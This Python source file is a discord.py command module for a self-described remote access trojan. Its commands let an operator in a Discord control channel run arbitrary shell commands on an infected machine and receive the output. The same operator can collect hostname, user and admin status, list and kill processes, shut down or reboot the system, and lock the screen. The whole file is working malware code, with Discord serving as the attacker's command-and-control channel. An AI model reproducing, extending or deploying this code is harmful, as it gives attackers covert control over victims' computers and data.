"""
System Commands - Cross Platform
"""

import os
import sys
import socket
import platform
import subprocess
import asyncio
import discord
from discord.ext import commands

from core.platform_detect import PLATFORM
from core.utils import Utils

class SystemCommands(commands.Cog):
    def __init__(self, bot, channel_id):
        self.bot = bot
        self.channel_id = channel_id
    
    def is_control_channel(self, ctx):
        return ctx.channel.id == self.channel_id
    
    @commands.command(name='shell', aliases=['cmd', 'exec', 'run', 'sh'])
    async def shell_command(self, ctx, *, command: str):
        """Execute shell command"""
        if not self.is_control_channel(ctx):
            return
        
        try:
            # Use appropriate shell
            if PLATFORM.is_windows:
                shell_cmd = command
            else:
                shell_cmd = command
            
            process = await asyncio.create_subprocess_shell(
                shell_cmd,
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.STDOUT
            )
            
            try:
                stdout, _ = await asyncio.wait_for(process.communicate(), timeout=60)
                output = Utils.safe_decode(stdout)
            except asyncio.TimeoutError:
                process.kill()
                await ctx.send("⏰ Command timed out (60s)")
                return
            
            if len(output) > 1900:
                with open('output.txt', 'w', encoding='utf-8') as f:
                    f.write(output)
                await ctx.send(file=discord.File('output.txt'))
                os.remove('output.txt')
            else:
                await ctx.send(f"```\n{output if output.strip() else '[No output]'}\n```")
                
        except Exception as e:
            await ctx.send(f"❌ Error: {str(e)}")
    
    @commands.command(name='sysinfo', aliases=['info', 'system'])
    async def system_info(self, ctx):
        """Get detailed system information"""
        if not self.is_control_channel(ctx):
            return
        
        try:
            import psutil
            
            # CPU
            cpu_percent = psutil.cpu_percent(interval=1)
            
            # Memory
            ram = psutil.virtual_memory()
            
            # Disk
            if PLATFORM.is_windows:
                disk = psutil.disk_usage('C:\\')
            else:
                disk = psutil.disk_usage('/')
            
            # Uptime
            boot_time = psutil.boot_time()
            from datetime import datetime
            uptime = datetime.now() - datetime.fromtimestamp(boot_time)
            
            # Username
            try:
                username = os.getlogin()
            except:
                username = os.environ.get('USER', os.environ.get('USERNAME', 'Unknown'))
            
            embed = discord.Embed(title="💻 System Information", color=0x00ff00)
            embed.add_field(name="Platform", value=f"`{PLATFORM.get_summary()['platform']}`", inline=True)
            embed.add_field(name="Hostname", value=f"`{socket.gethostname()}`", inline=True)
            embed.add_field(name="User", value=f"`{username}`", inline=True)
            embed.add_field(name="Architecture", value=f"`{platform.machine()}`", inline=True)
            embed.add_field(name="CPU", value=f"`{cpu_percent}%`", inline=True)
            embed.add_field(name="RAM", value=f"`{ram.percent}% ({Utils.format_size(ram.used)}/{Utils.format_size(ram.total)})`", inline=True)
            embed.add_field(name="Disk", value=f"`{disk.percent}% ({Utils.format_size(disk.used)}/{Utils.format_size(disk.total)})`", inline=True)
            embed.add_field(name="Uptime", value=f"`{str(uptime).split('.')[0]}`", inline=True)
            
            # Features
            features = PLATFORM.features
            available = [k for k, v in features.items() if v]
            embed.add_field(name="Features", value=f"`{', '.join(available[:5])}`", inline=False)
            
            await ctx.send(embed=embed)
            
        except Exception as e:
            await ctx.send(f"❌ Error: {str(e)}")
    
    @commands.command(name='processes', aliases=['ps', 'tasklist'])
    async def list_processes(self, ctx, count: int = 30):
        """List running processes"""
        if not self.is_control_channel(ctx):
            return
        
        try:
            import psutil
            
            processes = []
            for proc in psutil.process_iter(['pid', 'name', 'memory_percent', 'cpu_percent']):
                try:
                    info = proc.info
                    processes.append({
                        'pid': info['pid'],
                        'name': info['name'][:25],
                        'mem': info['memory_percent'] or 0,
                        'cpu': info['cpu_percent'] or 0
                    })
                except:
                    pass
            
            # Sort by memory usage
            processes.sort(key=lambda x: x['mem'], reverse=True)
            
            output = f"{'PID':>7} | {'MEM':>6} | {'CPU':>5} | NAME\n"
            output += "-" * 50 + "\n"
            
            for proc in processes[:count]:
                output += f"{proc['pid']:>7} | {proc['mem']:>5.1f}% | {proc['cpu']:>4.1f}% | {proc['name']}\n"
            
            if len(output) > 1900:
                with open('processes.txt', 'w') as f:
                    f.write(output)
                await ctx.send(file=discord.File('processes.txt'))
                os.remove('processes.txt')
            else:
                await ctx.send(f"```\n{output}\n```")
            
        except Exception as e:
            await ctx.send(f"❌ Error: {str(e)}")
    
    @commands.command(name='kill', aliases=['killprocess', 'terminate'])
    async def kill_process(self, ctx, identifier: str):
        """Kill process by PID or name"""
        if not self.is_control_channel(ctx):
            return
        
        try:
            import psutil
            
            killed = []
            
            if identifier.isdigit():
                pid = int(identifier)
                proc = psutil.Process(pid)
                proc.terminate()
                killed.append(f"PID {pid} ({proc.name()})")
            else:
                for proc in psutil.process_iter(['pid', 'name']):
                    if identifier.lower() in proc.info['name'].lower():
                        proc.terminate()
                        killed.append(f"{proc.info['name']} (PID {proc.info['pid']})")
            
            if killed:
                await ctx.send(f"✅ Killed:\n" + "\n".join(f"• {k}" for k in killed[:10]))
            else:
                await ctx.send("❌ No matching processes found")
                
        except Exception as e:
            await ctx.send(f"❌ Error: {str(e)}")
    
    @commands.command(name='shutdown')
    async def shutdown_system(self, ctx, delay: int = 0):
        """Shutdown the system"""
        if not self.is_control_channel(ctx):
            return
        
        await ctx.send(f"⚠️ Shutting down in {delay} seconds...")
        
        if PLATFORM.is_windows:
            os.system(f"shutdown /s /t {delay}")
        else:
            os.system(f"shutdown -h +{delay // 60}")
    
    @commands.command(name='restart', aliases=['reboot'])
    async def restart_system(self, ctx, delay: int = 0):
        """Restart the system"""
        if not self.is_control_channel(ctx):
            return
        
        await ctx.send(f"⚠️ Restarting in {delay} seconds...")
        
        if PLATFORM.is_windows:
            os.system(f"shutdown /r /t {delay}")
        else:
            os.system(f"shutdown -r +{delay // 60}")
    
    @commands.command(name='lock')
    async def lock_screen(self, ctx):
        """Lock the screen (Windows only)"""
        if not self.is_control_channel(ctx):
            return
        
        if PLATFORM.is_windows:
            import ctypes
            ctypes.windll.user32.LockWorkStation()
            await ctx.send("🔒 Screen locked")
        else:
            await ctx.send("❌ Lock only available on Windows")
    
    @commands.command(name='exit', aliases=['quit', 'die', 'stop'])
    async def exit_rat(self, ctx):
        """Terminate the RAT"""
        if not self.is_control_channel(ctx):
            return
        
        await ctx.send("👋 Shutting down RAT...")
        await self.bot.close()
        sys.exit(0)
    
    @commands.command(name='platform', aliases=['os'])
    async def show_platform(self, ctx):
        """Show platform and feature information"""
        if not self.is_control_channel(ctx):
            return
        
        info = PLATFORM.get_summary()
        
        embed = discord.Embed(title="🖥️ Platform Info", color=0x3498db)
        embed.add_field(name="Platform", value=f"`{info['platform']}`", inline=True)
        embed.add_field(name="Architecture", value=f"`{info['architecture']}`", inline=True)
        embed.add_field(name="Is Termux", value=f"`{PLATFORM.is_termux}`", inline=True)
        embed.add_field(name="Is Windows", value=f"`{PLATFORM.is_windows}`", inline=True)
        embed.add_field(name="Is Admin/Root", value=f"`{Utils.is_admin()}`", inline=True)
        
        # Features
        features = info['features']
        available = [f"✅ {k}" for k, v in features.items() if v]
        unavailable = [f"❌ {k}" for k, v in features.items() if not v]
        
        embed.add_field(name="Available Features", value="\n".join(available) if available else "None", inline=False)
        embed.add_field(name="Unavailable Features", value="\n".join(unavailable) if unavailable else "None", inline=False)
        
        await ctx.send(embed=embed)

async def setup(bot, channel_id):
    await bot.add_cog(SystemCommands(bot, channel_id))